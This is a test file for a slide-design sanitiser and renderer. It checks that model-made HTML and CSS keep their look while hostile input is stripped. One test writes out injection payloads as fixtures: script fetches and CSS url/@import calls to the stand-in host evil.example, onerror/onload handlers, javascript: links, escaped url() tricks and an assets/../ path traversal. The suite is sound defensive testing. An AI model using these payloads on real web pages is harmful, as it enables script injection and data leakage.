import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { after, test } from "node:test";
import sharp from "sharp";
import { closeRenderer, renderDesign, type Resource } from "../src/server/studio/visual/renderer";
import { sanitiseDesign, slideTexts, withSlideTexts } from "../src/server/studio/visual/sanitize";

after(() => closeRenderer());

const real = JSON.parse(readFileSync(new URL("./fixtures/slide-design.json", import.meta.url), "utf8")) as { css: string; slides: string[] };

test("a real model design passes the sanitiser without losing anything a reader would see", async () => {
  const names = [...new Set([...`${real.css}${real.slides.join("")}`.matchAll(/assets\/([a-z0-9.-]+)/gu)].map(match => match[1]))];
  const png = await sharp({ create: { width: 700, height: 450, channels: 3, background: "#4477aa" } }).png().toBuffer();
  const images = new Map<string, Resource>(names.map(name => [name, name.endsWith(".svg")
    ? { body: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><rect width="40" height="40" fill="#a33"/></svg>'), contentType: "image/svg+xml" }
    : { body: png, contentType: "image/png" }]));
  const clean = sanitiseDesign(real.css, real.slides, names);
  assert.deepEqual(clean.removed, []);
  const [before, afterwards] = [await renderDesign({ ...real, images }), await renderDesign({ css: clean.css, slides: clean.slides, images })];
  assert.deepEqual(afterwards.checks.flat().filter(check => check.severity === "error"), []);
  for (const [index, slide] of before.pngs.entries()) assert.ok(slide.equals(afterwards.pngs[index]), `slide ${index + 1} changed`);
});

test("hostile markup comes out with no script, handler, form, foreign URL or way out of its slide", async () => {
  const html = [
    `<script>fetch("https://evil.example")</script><style>*{display:none}</style><iframe src="https://evil.example"></iframe><form action="https://evil.example"><input name="q"></form>`,
    `<img src="https://evil.example/a.png" onerror="alert(1)"><img src="assets/../secret.png"><img src="assets/other.png"><img src="data:image/svg+xml,<svg onload=alert(1)>">`,
    `<a href="javascript:alert(1)">link</a><div style="background:u\\72l(https://evil.example/b)">x</div><div style="background:&#117;rl(//evil.example/c)">y</div>`,
    `<svg onload="alert(1)"><use href="https://evil.example/d.svg#x"/><foreignObject><script>alert(1)</script></foreignObject><rect fill="url(https://evil.example/e)" width="9" height="9"/><animate attributeName="x"/></svg>`,
    `</section><section class="slide">a second frame</section><object data="x"></object><p>1 < 2 & fine</p>`,
  ].join("");
  const css = [
    `@import "https://evil.example/f.css";@import url(https://evil.example/g.css);@font-face{font-family:x;src:url(https://evil.example/h)}`,
    `.a{background:url("https://evil.example/i")}.b{background:image-set("https://evil.example/j" 1x)}.c{--u:url(https://evil.example/k);background:var(--u)}`,
    `.d::before{content:"</style><script>alert(1)</script>"}@media (a</style><script>alert(1)</script>){.e{color:red}}.f{position:fixed;color:red}`,
    `body>section.slide{width:50px;height:50px}`,
  ].join("");
  const clean = sanitiseDesign(css, [html], ["photo.png"]);
  const written = `${clean.css}${clean.slides[0]}`;
  assert.doesNotMatch(written, /evil\.example|<\/?(?:script|style|iframe|form|input|object|foreignobject|animate)|\son\w+=|javascript:|data:|@import|@font-face|fixed/iu);
  assert.doesNotMatch(clean.css, /</u);
  assert.match(clean.slides[0], /1 &lt; 2 &amp; fine/u);
  assert.ok(clean.removed.some(note => note.includes("not one of the listed assets")));

  const render = await renderDesign({ css: clean.css, slides: clean.slides, images: new Map() });
  assert.equal(render.checks.flat().some(check => check.message.includes("was refused")), false);
  const { width, height } = await sharp(render.pngs[0]).metadata();
  assert.deepEqual([render.pngs.length, width, height], [1, 1080, 1350]);
});

test("a design cannot resize, hide, leave or cover the slide frame", async () => {
  const css = `body{display:flex}.slide{display:none;max-width:600px;scale:.5}section:not(#x){width:500px!important;height:400px!important}.x{--p:fixed;position:var(--p);inset:0;background:red}`;
  const clean = sanitiseDesign(css, ["<p>One</p>", `<svg><section><div class="x">Two</div></section></svg></section><section class="slide">Three`], []);
  const { pngs } = await renderDesign({ css: clean.css, slides: clean.slides, images: new Map() });
  assert.equal(pngs.length, 2);
  for (const png of pngs) { const { width, height } = await sharp(png).metadata(); assert.deepEqual([width, height], [1080, 1350]); }
  assert.doesNotMatch(clean.css, /position/u);
});

test("hostile input of the largest accepted size is read in linear time", () => {
  const started = performance.now();
  for (const html of [`"<a"`.repeat(10_000), "<a ".repeat(13_000), "<script/>".repeat(4_400), "<!".repeat(20_000)]) sanitiseDesign("", [html], []);
  for (const css of [`url(${" ".repeat(79_000)}`, "{".repeat(80_000), "a{b:calc(".repeat(8_800), `"'`.repeat(40_000)]) sanitiseDesign(css, [], []);
  assert.ok(performance.now() - started < 3_000);
});

test("the checks find text outside the slide, text too small to read and a missing picture", async () => {
  const slide = `<p style="position:absolute;left:900px;font-size:60px;white-space:nowrap">Runs off the right side</p><p style="font-size:20px">Tiny</p><img src="assets/gone.png" alt="">`;
  const { checks } = await renderDesign({ css: "", slides: [slide], images: new Map() });
  assert.deepEqual(checks[0].map(check => [check.kind, check.severity]), [["overflow", "error"], ["min_size", "warning"], ["image", "error"], ["image", "error"]]);
});

test("text edited by hand lands in its own place and stays text", () => {
  const html = `<div class="a">One <b>two</b><br>three</div>`;
  assert.deepEqual(slideTexts(html), ["One", "two", "three"]);
  assert.equal(withSlideTexts(html, ["One", "<i>2</i>", "three"], []), `<div class="a">One <b>&lt;i&gt;2&lt;/i&gt;</b><br>three</div>`);
  assert.equal(withSlideTexts(html, ["One", "two"], []), null);
});
